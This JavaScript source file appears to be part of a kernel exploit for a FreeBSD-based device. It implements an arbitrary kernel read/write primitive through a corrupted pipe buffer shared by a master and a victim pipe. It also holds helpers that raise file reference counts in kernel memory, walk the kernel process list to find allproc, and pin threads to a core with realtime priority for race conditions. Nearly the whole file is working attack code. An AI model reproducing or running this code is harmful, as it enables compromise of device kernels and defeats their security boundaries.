//#region Constants
const PAGE_SIZE = 0x4000;

const F_SETFL = 4;
const O_NONBLOCK = 4;
const FIOSETOWN = 0x8004667c;

const AF_UNIX = 1;
const AF_INET = 2;
const AF_ROUTE = 17;
const AF_INET6 = 28;
const SOCK_STREAM = 1;
const SOCK_RAW = 3;

const RTP = 0x100;
const RTP_SET = 1;
const CPU_WHICH_TID = 1;
const CPU_LEVEL_WHICH = 3;
const RTP_PRIO_REALTIME = 2;
const MAIN_CORE = 9;

const master_pipe = new Array(2);
const victim_pipe = new Array(2);

let fdt_ofiles;
let kv;
//#endregion
//#region Classes
class KernelView extends DataView {
  constructor(master_pipe, victim_pipe) {
    super(new ArrayBuffer(8));

    for (const fds of [master_pipe, victim_pipe]) {
      if (!Array.isArray(fds) || fds.length !== 2) {
        throw new Error('pipe should have 2 fds for r/w');
      }
    }

    this.master_pipe = master_pipe.slice();
    this.victim_pipe = victim_pipe.slice();

    this.pipe_buf = pipebuf.new();
    this.pipe_buf.size = PAGE_SIZE;
  }

  async init() {
    for (const fd of [...this.master_pipe, ...this.victim_pipe]) {
      if ((await fn.fcntl.invoke(fd, F_SETFL, O_NONBLOCK)) === -1) {
        throw new SyscallError(`Unable to fcntl fd ${fd}`);
      }
    }
  }

  get dv_backing() {
    return this.buffer.data();
  }

  get pipe_backing() {
    return this.pipe_buf.buffer;
  }

  set pipe_backing(addr) {
    if (addr.eq(0)) {
      throw new Error('Empty addr !!');
    }

    this.pipe_buf.buffer = addr;
  }

  set pipe_count(count) {
    if (count < 0 || count > 0xffffffff) {
      throw new RangeError(`count ${count} out of range !!`);
    }

    this.pipe_buf.cnt = count;
  }

  async flush() {
    if ((await fn.write.invoke(this.master_pipe[1], this.pipe_buf.addr, pipebuf.sizeof)).eq(-1)) {
      throw new SyscallError(`Unable to write to fd ${this.master_pipe[1]} !!`);
    }

    if ((await fn.read.invoke(this.master_pipe[0], this.pipe_buf.addr, pipebuf.sizeof)).eq(-1)) {
      throw new SyscallError(`Unable to read from fd ${this.master_pipe[0]} !!`);
    }
  }

  async kread(dst, src, size) {
    this.pipe_backing = src;
    this.pipe_count = size;
    await this.flush();

    const n = await fn.read.invoke(this.victim_pipe[0], dst, size);
    if (n.eq(-1)) {
      throw new SyscallError(`Unable to read from fd ${this.victim_pipe[0]} !!`);
    }
  }

  async kwrite(dst, src, size) {
    this.pipe_backing = dst;
    this.pipe_count = size;
    await this.flush();

    const n = await fn.write.invoke(this.victim_pipe[1], src, size);
    if (n.eq(-1)) {
      throw new SyscallError(`Unable to write to fd ${this.victim_pipe[1]} !!`);
    }
  }

  async getBInt(byteOffset, littleEndian = false) {
    await this.kread(this.dv_backing, this.pipe_backing.add(byteOffset), 8);

    return super.getBInt(0, littleEndian);
  }

  async getInt32(byteOffset, littleEndian = false) {
    await this.kread(this.dv_backing, this.pipe_backing.add(byteOffset), 4);

    return super.getInt32(0, littleEndian);
  }

  async getUint16(byteOffset, littleEndian = false) {
    await this.kread(this.dv_backing, this.pipe_backing.add(byteOffset), 2);

    return super.getUint16(0, littleEndian);
  }

  async setBInt(byteOffset, value, littleEndian = false) {
    super.setBInt(0, value, littleEndian);

    await this.kwrite(this.pipe_backing.add(byteOffset), this.dv_backing, 8);
  }

  async setInt32(byteOffset, value, littleEndian = false) {
    super.setInt32(0, value, littleEndian);

    await this.kwrite(this.pipe_backing.add(byteOffset), this.dv_backing, 4);
  }

  async setUint8(byteOffset, value) {
    super.setUint8(0, value);

    await this.kwrite(this.pipe_backing.add(byteOffset), this.dv_backing, 1);
  }

  async setUint32(byteOffset, value, littleEndian = false) {
    super.setUint32(0, value, littleEndian);

    await this.kwrite(this.pipe_backing.add(byteOffset), this.dv_backing, 4);
  }
}
//#endregion
//#region Functions
async function pin_to_core(core) {
  const mask = cpuset.new();

  mask.bits0 = 1 << core;

  if ((await fn.cpuset_setaffinity.invoke(CPU_LEVEL_WHICH, CPU_WHICH_TID, -1, cpuset.sizeof, mask.addr)) === -1) {
    throw new SyscallError(`Unable to setaffinity to core ${core}`);
  }

  mem.free(mask.addr);
}

async function set_rtprio(value) {
  const prio = rtprio.new();

  prio.type = RTP_PRIO_REALTIME;
  prio.prio = value;

  if ((await fn.rtprio_thread.invoke(RTP_SET, 0, prio.addr)) === -1) {
    throw new SyscallError(`Unable to set priority to ${value}`);
  }

  mem.free(prio.addr);
}

async function make_socket(domain, type, protocol = 0) {
  const sock = await fn.socket.invoke(domain, type, protocol);
  if (sock === -1) {
    throw new SyscallError('Unable to create socket !!');
  }

  return sock;
}

async function make_socketpair(domain, type, protocol = 0) {
  const pair_addr = mem.alloc(8);

  if ((await fn.socketpair.invoke(domain, type, protocol, pair_addr)) === -1) {
    throw new SyscallError('Unable to create socket pair !!');
  }

  const view = arw.view(pair_addr);
  const fds = [view.getInt32(0, true), view.getInt32(4, true)];

  mem.free(pair_addr);

  return fds;
}

async function make_pipe() {
  const pair_addr = mem.alloc(8);

  if ((await fn.pipe2.invoke(pair_addr)) === -1) {
    throw new SyscallError('Unable to create pipe !!');
  }

  const view = arw.view(pair_addr);
  const fds = [view.getInt32(0, true), view.getInt32(4, true)];

  mem.free(pair_addr);

  return fds;
}

async function close_fd(fd) {
  if (!Number.isFinite(fd) || fd === 0) {
    return;
  }

  if ((await fn.close.invoke(fd)) === -1) {
    throw new SyscallError(`Unable to close fd ${fd} !!`);
  }
}

async function make_karw_pipe() {
  [master_pipe[0], master_pipe[1]] = await make_pipe();
  [victim_pipe[0], victim_pipe[1]] = await make_pipe();
}

async function free_karw_pipe() {
  if (kv !== undefined) {
    return;
  }

  for (const fd of [...master_pipe, ...victim_pipe]) {
    await close_fd(fd);
  }
}

async function name2oid(name) {
  if (typeof name !== 'string') {
    throw new Error('Not a string !!');
  }

  if (name.length === 0) {
    throw new Error('Empty string !!');
  }

  const parts = name.split('.');
  if (parts.some((part) => part.trim().length === 0)) {
    throw new Error('Invalid format !!');
  }

  const oid = new Uint32Array([0, 3]);
  const mib = new Uint32Array(parts.length);
  const mib_len_addr = mem.alloc(8);

  arw.view(mib_len_addr).setUint32(0, mib.byteLength, true);

  if ((await fn.sysctl.invoke(oid.buffer.data(), oid.length, mib.buffer.data(), mib_len_addr, name, name.length)) === -1) {
    throw new SyscallError('Unable to sysctl !!');
  }

  mem.free(mib_len_addr);

  return mib;
}

function kview(addr) {
  if (kv === undefined) {
    throw new Error('Kernel view not initialized !!');
  }

  kv.pipe_backing = addr;

  return kv;
}

async function fget(fd) {
  return await kview(fdt_ofiles).getBInt(fd * k_filedesc_sizeof, true);
}

async function fhold(fp) {
  const f_count = await kview(fp).getInt32(0x28, true);
  await kview(fp).setInt32(0x28, f_count + 1, true);
}

async function inc_karw_pipe_refcnt() {
  for (const fd of [...master_pipe, ...victim_pipe]) {
    await fhold(await fget(fd));
  }
}

async function pfind(pid) {
  let proc = await kview(allproc).getBInt(0, true);
  while (proc.neq(0)) {
    if ((await kview(proc).getInt32(k_proc_pid, true)) === pid) break;

    proc = await kview(proc).getBInt(0, true);
  }

  return proc;
}

async function find_all_proc() {
  if (allproc !== undefined) {
    return;
  }

  const tmp_pipe = await make_pipe();

  try {
    const pid = await fn.getpid.invoke();
    const pid_addr = mem.alloc(4);
    arw.view(pid_addr).setInt32(0, pid, true);

    if ((await fn.ioctl.invoke(tmp_pipe[0], FIOSETOWN, pid_addr)) === -1) {
      throw new SyscallError(`Unable to ioctl fd ${tmp_pipe[0]} !!`);
    }

    mem.free(pid_addr);

    const fp = await fget(tmp_pipe[0]);
    const f_data = await kview(fp).getBInt(0, true);
    const pipe_sigio = await kview(f_data).getBInt(k_pipe_sigio, true);
    let proc = await kview(pipe_sigio).getBInt(0, true);

    const mask = new BInt('0xffffffff00000000');
    while (proc.and(mask).neq(mask)) {
      proc = await kview(proc).getBInt(8, true);
    }

    allproc = proc;
  } finally {
    for (const fd of tmp_pipe) {
      await close_fd(fd);
    }
  }
}
//#endregion
//#region Structs
const cpuset = new Struct('cpuset', [
  { type: 'Uint64', name: 'bits0' },
  { type: 'Uint64', name: 'bits1' },
]);

const rtprio = new Struct('rtprio', [
  { type: 'Uint16', name: 'type' },
  { type: 'Uint16', name: 'prio' },
]);

const sockaddr_in = new Struct('sockaddr_in', [
  { type: 'Uint8', name: 'sin_len' },
  { type: 'Uint8', name: 'sin_family' },
  { type: 'Uint16', name: 'sin_port' },
  { type: 'Uint32', name: 'sin_addr' },
  { type: 'Uint8', name: 'sin_zero', count: 8 },
]);

const pipebuf = new Struct('pipebuf', [
  { type: 'Uint32', name: 'cnt' },
  { type: 'Uint32', name: 'in' },
  { type: 'Uint32', name: 'out' },
  { type: 'Uint32', name: 'size' },
  { type: 'Uint64', name: 'buffer' },
]);
//#endregion
